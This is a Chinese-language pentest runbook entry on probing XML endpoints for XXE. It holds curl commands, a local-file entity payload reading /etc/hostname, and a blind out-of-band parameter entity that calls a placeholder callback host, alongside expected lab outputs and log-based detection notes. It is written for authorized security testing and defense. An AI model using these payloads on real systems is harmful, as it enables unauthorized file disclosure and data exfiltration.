# XXE 探测与外部实体分支（R-WEB-37）

- 服务：HTTP/XML 解析接口 ｜ 端口：`<PORT>` ｜ 动作：验证 XML 外部实体解析、错误回显与带外实体条件 ｜ 工具：`curl`、`lxml`/目标 XML 解析器 ｜ 适用系统与版本：curl 8.x；本地靶场为 Python 3.14 + Flask 3.1.3 + lxml 6.1.3 ｜ 前提：获得授权；接口接收 XML 并允许 DTD/外部实体或存在错误回显 ｜ 占位符：`<TARGET_IP>`、`<PORT>`、`<CALLBACK_HOST>`、`<CALLBACK_PATH>` ｜ 证据状态：靶场实测

## 本地文件实体读取与基线

`printf '%s\n' '<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>' '<root>&xxe;</root>' > xxe.xml`
条件：需要构造引用本地文件的外部实体 XML、且目标 XML 解析器允许外部实体时使用。
作用：生成包含 `SYSTEM "file:///etc/hostname"` 实体的请求体；把文件路径替换为授权范围内可读的测试文件即可验证同类读取。
`curl -sS -X POST -H 'Content-Type: application/xml' --data-binary @xxe.xml "http://<TARGET_IP>:<PORT>/xml" -w ' code=%{http_code}\n'`
条件：需要把 XML 作为原始请求体提交、确认解析器是否展开外部实体时使用。
作用：本地靶场返回 `xml_text=` 加主机名与 `code=200`，说明实体被解析并回显；必须显式设置 `Content-Type: application/xml`，否则部分实现按表单处理并返回空文档。
`printf '%s\n' '<root>plain</root>' > plain.xml`
条件：需要与外部实体请求做对照，确认接口正常解析 XML 时使用。
作用：生成不含 DTD 的最小 XML；后续提交成功返回 `xml_text=plain` 可作为基线，避免把接口本身不可用误判为 XXE 失败。
`curl -sS -X POST -H 'Content-Type: application/xml' --data-binary @plain.xml "http://<TARGET_IP>:<PORT>/xml" -w ' code=%{http_code}\n'`
条件：已完成上一基线构造、需要确认普通 XML 返回结构时使用。
作用：本地返回 `xml_text=plain` 与 `code=200`；若普通 XML 也失败，应先排查认证、Content-Type、编码和路由。

## 错误回显与带外实体分支

`printf '%s\n' '<root><child></root>' > bad.xml`
条件：需要确认解析错误是否回显、是否暴露解析器类型或堆栈信息时使用。
作用：构造标签不匹配的 XML，随后提交用于观察错误信息是否泄露细节。
`curl -sS -X POST -H 'Content-Type: application/xml' --data-binary @bad.xml "http://<TARGET_IP>:<PORT>/xml" -w ' code=%{http_code}\n'`
条件：目标对格式错误返回错误详情且允许授权测试时使用。
作用：本地返回 400 与 `xml_error=XMLSyntaxError: Opening and ending tag mismatch...`；错误回显可帮助确认解析器与调试模式，但不应写入真实敏感数据。
`printf '%s\n' '<!DOCTYPE root [<!ENTITY % ext SYSTEM "http://<CALLBACK_HOST>/<CALLBACK_PATH>"> %ext;]><root/>' > blind_xxe.xml`
条件：外部实体结果不回显、但目标允许参数实体和出站 HTTP 请求时使用；`<CALLBACK_HOST>` 必须是授权可控监听器。
作用：构造外部 DTD 参数实体用于盲 OOB 验证；本地 Flask 靶场未触发回连，该分支按文档性与前置条件记录。
`curl -sS -X POST -H 'Content-Type: application/xml' --data-binary @blind_xxe.xml "http://<TARGET_IP>:<PORT>/xml" -w ' code=%{http_code}\n'`
条件：已部署授权监听器并准备观察目标是否发起出站请求时使用。
作用：提交盲 XXE 请求并检查监听器日志；若没有回连，需排查 `no_network`、DTD 禁用、出站防火墙、代理或解析器扩展。

## 预期输出与失败分支

- 本地靶场外部实体请求返回 `xml_text=` 主机名与 200，普通 XML 返回 `xml_text=plain`，错误 XML 返回 400 与 `xml_error=XMLSyntaxError`；这些分支说明解析器启用了外部实体且错误可回显。
- 常见失败包括 DTD 被禁用、仅允许本地 DTD、外部实体为 `false`、`no_network=true`、解析器禁止 `SYSTEM`/参数实体、返回内容被转义、请求体不是 XML 而返回 `Document is empty`。
- 盲 XXE 依赖出站网络和外部 DTD 解析，本地隔离靶场没有收到回调，不能据此判定所有目标都不存在盲 XXE；应在授权监听器与目标允许的环境下单独验证。
- 错误回显中的路径、解析器版本和堆栈可用于进一步分析，但也可能包含真实敏感信息；记录时只保留必要字段并注意数据最小化。

## 对应检测观测

- Web 访问日志出现 `Content-Type: application/xml`、POST 请求体含 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM`、`file://` 或外部 DTD URL 的特征。
- 应用错误日志出现 XML 解析异常、lxml/libxml2 错误、实体展开错误或外部资源访问失败；系统日志可能出现目标进程读取本地文件的记录。
- 若触发带外回调，监听器记录到源地址与请求路径；出口防火墙、代理和 DNS 日志也会记录到目标访问外部主机的连接尝试。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地授权隔离靶场用 curl 与 lxml 6.1.3 实测本地文件外部实体、普通 XML 基线和格式错误回显；盲 OOB 参数实体分支在本地未回连，按文档与前置条件记录；相关机制见 [XML与XXE防护](../../XML与XXE防护/README.md)。
